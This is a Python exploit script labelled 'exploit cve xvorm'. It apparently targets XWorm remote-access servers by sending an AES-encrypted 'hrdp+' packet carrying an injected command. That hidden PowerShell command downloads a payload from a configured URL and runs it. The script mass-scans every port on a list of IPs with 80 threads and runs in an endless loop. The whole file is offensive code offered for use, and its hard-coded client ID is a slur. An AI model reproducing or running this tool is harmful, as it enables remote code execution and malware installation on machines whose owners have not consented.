import socket
import io
import time
import hashlib
import os
import configparser
import threading
from queue import Queue
from Cryptodome.Cipher import AES
from Cryptodome.Util.Padding import pad
from colorama import Fore, init
import platform

# Initialize colorama
init()

class Packet:
    def __init__(self, *data: list[bytes]):
        self.data = data

    def write_bytes(self, into):
        into.write(b'<Xwormmm>'.join(self.data))
    
    def get_bytes(self):
        b = io.BytesIO()
        self.write_bytes(b)
        return b.getbuffer().tobytes()

def genid(length=8):
    return 'sybauretard'

def sendpacket(sock, packet, key):
    key_hash = hashlib.md5(key.encode('utf-8')).digest()
    crypto = AES.new(key_hash, AES.MODE_ECB)
    data = packet.get_bytes()
    encrypted = crypto.encrypt(pad(data, 16))
    sock.send(str(len(encrypted)).encode('utf-8') + b'\0')
    sock.send(encrypted)
    return encrypted

def rce(host, port, key, file_url):
    try:
        client_id = genid()

        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5)
        sock.connect((host, port))
        handshake_packet = Packet(b'hrdp', client_id.encode('utf-8'))
        sendpacket(sock, handshake_packet, key)
        time.sleep(0.5)
        
        file_extension = '.bat' if file_url.lower().endswith('.bat') else '.exe'
        random_filename = f"{genid(5)}{file_extension}"
        
        if file_extension == '.bat':
            ps_command = f"start powershell.exe -WindowStyle Hidden $url = \\\"{file_url}\\\"; taskkill /f /IM mstsc.exe; $outputPath = \\\"$env:TEMP\\\\{random_filename}\\\"; Invoke-WebRequest -Uri $url -OutFile $outputPath; Start-Process -FilePath 'cmd.exe' -ArgumentList '/c', $outputPath; taskkill /f /IM mstsc.exe"
        else:
            ps_command = f"start powershell.exe -WindowStyle Hidden $url = \\\"{file_url}\\\"; taskkill /f /IM mstsc.exe; $outputPath = \\\"$env:TEMP\\\\{random_filename}\\\"; Invoke-WebRequest -Uri $url -OutFile $outputPath; Start-Sleep -s 3; cmd.exe /c start \"\" $outputPath; taskkill /f /IM mstsc.exe; "
        
        exploit_packet = Packet(
            b'hrdp+', 
            client_id.encode('utf-8'), 
            b" lol", 
            f"\" & {ps_command}".encode('utf-8'),
            b"1:1"
        )
        
        sendpacket(sock, exploit_packet, key)
        sock.close()
        
        print(Fore.GREEN + f"[+] Success on {host}:{port}" + Fore.RESET)
        return True
    except Exception as e:
        print(Fore.RED + f"[-] Failed on {host}:{port} - {str(e)}" + Fore.RESET)
        return False

def worker(queue, key, file_url, results):
    while not queue.empty():
        host, port = queue.get()
        if rce(host, port, key, file_url):
            results.append((host, port))
        queue.task_done()

def load_config():
    config = configparser.ConfigParser()
    if not os.path.exists('config.ini'):
        # Create default config if it doesn't exist
        config['SETTINGS'] = {
            'key': 'your_key_here',
            'file_url': 'http://example.com/payload.exe',
            'start_port': '1',
            'end_port': '65535',
            'threads': '80',
            'ip_file': 'ips.txt'
        }
        with open('config.ini', 'w') as configfile:
            config.write(configfile)
        print(Fore.YELLOW + "[!] Created config.ini with default values. Please edit it and run again." + Fore.RESET)
        exit()
    
    config.read('config.ini')
    return config['SETTINGS']

def load_ips(ip_file):
    if not os.path.exists(ip_file):
        print(Fore.RED + f"[!] IP file {ip_file} not found!" + Fore.RESET)
        exit()
    
    with open(ip_file, 'r') as f:
        ips = [line.strip() for line in f if line.strip()]
    
    if not ips:
        print(Fore.RED + "[!] No IP addresses found in the file!" + Fore.RESET)
        exit()
    
    return ips

def main():
    os.system("cls") if platform.system() == "Windows" else os.system("clear")
    print(
        Fore.RED +
        r"""
exploit cve xvorm                                                                      
"""
    )
    
    config = load_config()
    key = config['key']
    file_url = config['file_url']
    start_port = int(config['start_port'])
    end_port = int(config['end_port'])
    threads = int(config['threads'])
    ip_file = config['ip_file']
    
    ips = load_ips(ip_file)
    
    print(Fore.CYAN + "\n[+] Configuration loaded:" + Fore.RESET)
    print(f"Key: {key}")
    print(f"File URL: {file_url}")
    print(f"Port range: {start_port}-{end_port}")
    print(f"Threads: {threads}")
    print(f"IPs loaded: {len(ips)}\n")
    
    queue = Queue()
    results = []
    
    # Add all IP:port combinations to the queue
    for ip in ips:
        for port in range(start_port, end_port + 1):
            queue.put((ip, port))
    
    # Create and start threads
    for _ in range(threads):
        t = threading.Thread(target=worker, args=(queue, key, file_url, results))
        t.daemon = True
        t.start()
    
    print(Fore.YELLOW + f"[+] Scanning {len(ips)} IPs with {threads} threads..." + Fore.RESET)
    
    # Wait for all tasks to complete
    queue.join()
    
    print(Fore.GREEN + "\n[+] Scan completed!" + Fore.RESET)
    print(Fore.CYAN + "\n[+] Results:" + Fore.RESET)
    for host, port in results:
        print(Fore.GREEN + f"{host}:{port}" + Fore.RESET)
    
    if not results:
        print(Fore.RED + "No successful connections found." + Fore.RESET)

if __name__ == "__main__":
    try:
        while True:
            main()
            time.sleep(1)  # Опционально: пауза между итерациями
    except KeyboardInterrupt:
        print(Fore.RED + "\n[!] Scan interrupted by user" + Fore.RESET)
        exit()
    except Exception as e:
        print(Fore.RED + f"\n[!] Unexpected error: {str(e)}" + Fore.RESET)
        exit()
